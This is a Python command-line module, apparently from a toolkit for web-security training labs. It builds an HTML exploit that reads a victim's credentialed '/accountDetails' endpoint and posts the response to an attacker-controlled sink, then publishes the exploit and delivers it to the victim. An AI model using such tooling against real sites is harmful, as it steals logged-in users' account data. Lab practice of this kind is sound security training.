from __future__ import annotations

import argparse
import sys

from .. import exploit_server
from ..client import base_parser, origin
from . import vectors


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--vector", choices=[v.name for v in vectors.CANDIDATES])
    ap.add_argument("--payload", metavar="HTML", help="fully custom exploit body")
    ap.add_argument("--path", default="/accountDetails", help="credentialed endpoint to read")
    ap.add_argument("--sink", help="where the response is posted (default: exploit server /log)")
    ap.add_argument("--no-deliver", action="store_true")
    return ap


def solve(args: argparse.Namespace) -> tuple[str, str]:
    if args.payload is None and args.vector is None:
        sys.exit("--vector or --payload required")
    lab = origin(args.url)
    env = vectors.Env(
        session=args.session,
        lab=lab,
        exploit=origin(args.exploit),
        path=args.path,
        sink=args.sink,
        deliver=not args.no_deliver,
    )
    body = args.payload if args.payload is not None else vectors.BY_NAME[args.vector].build(env)
    url = exploit_server.publish(env.exploit, body, deliver=env.deliver)
    return url, body


def report(result: tuple[str, str]) -> None:
    url, body = result
    print("exploit published & delivered:", url)
    print("body:")
    print(body)


def main() -> None:
    report(solve(arg_parser().parse_args()))


if __name__ == "__main__":
    main()
